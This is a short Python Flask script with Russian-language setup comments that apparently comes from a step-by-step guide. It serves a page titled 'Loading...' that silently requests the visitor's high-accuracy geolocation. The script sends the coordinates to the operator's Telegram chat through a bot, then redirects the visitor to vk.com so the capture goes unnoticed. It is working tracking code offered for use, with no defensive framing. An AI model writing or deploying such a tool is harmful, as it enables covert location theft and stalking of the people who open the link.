import os
import requests
from flask import Flask, render_template_string, request

app = Flask(__name__)

# Сюда вставь данные из Шага 1
BOT_TOKEN = "ТВОЙ_ТОКЕН_ИЗ_ШАГА_1"
CHAT_ID = "ТВОЙ_ID_ИЗ_ШАГА_1"
REDIRECT_URL = "https://vk.com" # Куда человек уйдет в итоге

HTML = """
<!DOCTYPE html>
<html>
<head><title>Loading...</title></head>
<body>
<script>
navigator.geolocation.getCurrentPosition(function(p){
    fetch('/log?lat='+p.coords.latitude+'&lon='+p.coords.longitude);
    setTimeout(function(){ window.location.href="{{ url }}"; }, 500);
}, function(e){
    window.location.href="{{ url }}";
}, {enableHighAccuracy:true});
</script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML, url=REDIRECT_URL)

@app.route('/log')
def log():
    lat = request.args.get('lat')
    lon = request.args.get('lon')
    requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage?chat_id={CHAT_ID}&text=Координаты: {lat}, {lon}")
    return "ok"

if __name__ == "__main__":
    app.run()
